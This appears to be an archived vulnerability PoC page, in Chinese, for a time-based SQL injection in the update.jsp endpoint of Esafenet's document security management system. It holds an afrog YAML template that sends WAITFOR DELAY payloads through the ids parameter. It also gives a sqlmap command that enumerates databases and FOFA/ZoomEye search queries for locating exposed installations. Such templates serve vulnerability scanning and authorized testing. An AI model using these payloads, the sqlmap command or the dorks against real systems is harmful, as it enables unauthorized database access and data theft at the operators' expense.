---
title: 'esafenet-update-time-sqli-1: 亿赛通文档安全管理系统update.jsp sql时间注入'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 亿赛通文档安全管理系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/esafenet-update-time-sqli-1.yaml
biupoc_url: https://poc.biu.life/ti/BDlCnb2JOQ5Y9n5eZEfZKChubXciEYGdBxyNTfBllKUKC1rDrsQ3Yd3bXuxzGC-xHDICnz1laHFDmibbocej52Sil7mW2m1zt3g6K9cXrck19WAkdQMpJskFzVG6gwN1JvSdpbxewkjHCaxff56zgw
references:
- https://blog.csdn.net/hackzkaq/article/details/133923151
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%BA%BF%E8%B5%9B%E9%80%9A%E7%94%B5%E5%AD%90%E6%96%87%E6%A1%A3%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E4%BA%BF%E8%B5%9B%E9%80%9Aupdate%E6%8E%A5%E5%8F%A3sql%E6%B3%A8%E5%85%A5.md
- https://cn-sec.com/archives/2952434.html
- https://github.com/ax1sX/SecurityList/blob/main/Java_OA/CDGServer3_old.md
- https://cn-sec.com/archives/2120821.html
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
---

# esafenet-update-time-sqli-1: 亿赛通文档安全管理系统update.jsp sql时间注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BDlCnb2JOQ5Y9n5eZEfZKChubXciEYGdBxyNTfBllKUKC1rDrsQ3Yd3bXuxzGC-xHDICnz1laHFDmibbocej52Sil7mW2m1zt3g6K9cXrck19WAkdQMpJskFzVG6gwN1JvSdpbxewkjHCaxff56zgw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：亿赛通文档安全管理系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

亿赛通电子文档安全管理系统update.jsp存在延迟注入。python3 sqlmap.py -u "https://xxxxx/CDGServer3/workflowE/useractivate/update.jsp?flag=1&ids=1,3)" --batch --dbsfofa: title="电子文档安全管理系统" && product="亿赛通-电子文档安全管理系统"zoomeye: app:"亿赛通电子文档安全管理系统"

## PoC

```yaml
id: esafenet-update-time-sqli-1

info:
  name: 亿赛通文档安全管理系统update.jsp sql时间注入
  author: zan8in
  severity: high
  verified: true
  description: |-
    亿赛通电子文档安全管理系统update.jsp存在延迟注入。
    python3 sqlmap.py -u "https://xxxxx/CDGServer3/workflowE/useractivate/update.jsp?flag=1&ids=1,3)" --batch --dbs
    fofa: title="电子文档安全管理系统" && product="亿赛通-电子文档安全管理系统"
    zoomeye: app:"亿赛通电子文档安全管理系统"
  reference:
    - https://mp.weixin.qq.com/s/ClWs4d3l_2ZsNvCJFiY9gg
  tags: esafenet,sqli
  created: 2023/10/18

rules:
  r0:
    request:
      method: GET
      path: "/CDGServer3/workflowE/useractivate/update.jsp?flag=1&ids=1,3);WAITFOR DELAY '00:00:10'--"
    expression: response.body.bcontains(b'激活成功！激活人数为') && response.latency <= 11000 &&  response.latency >= 10000
  r1:
    request:
      method: GET
      path: "/CDGServer3/workflowE/useractivate/update.jsp?flag=1&ids=1,3);WAITFOR DELAY '00:00:5'--"
    expression: response.body.bcontains(b'激活成功！激活人数为') && response.latency <= 6000 &&  response.latency >= 5000
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_esafenet-update-time-sqli-1-亿赛通文档安全管理系统update-jsp-sql时间注入.yaml`](../../pocs/2025/2025_esafenet-update-time-sqli-1-亿赛通文档安全管理系统update-jsp-sql时间注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/esafenet-update-time-sqli-1.yaml
- https://blog.csdn.net/hackzkaq/article/details/133923151
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%BA%BF%E8%B5%9B%E9%80%9A%E7%94%B5%E5%AD%90%E6%96%87%E6%A1%A3%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E4%BA%BF%E8%B5%9B%E9%80%9Aupdate%E6%8E%A5%E5%8F%A3sql%E6%B3%A8%E5%85%A5.md
- https://cn-sec.com/archives/2952434.html
- https://github.com/ax1sX/SecurityList/blob/main/Java_OA/CDGServer3_old.md
- https://cn-sec.com/archives/2120821.html
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
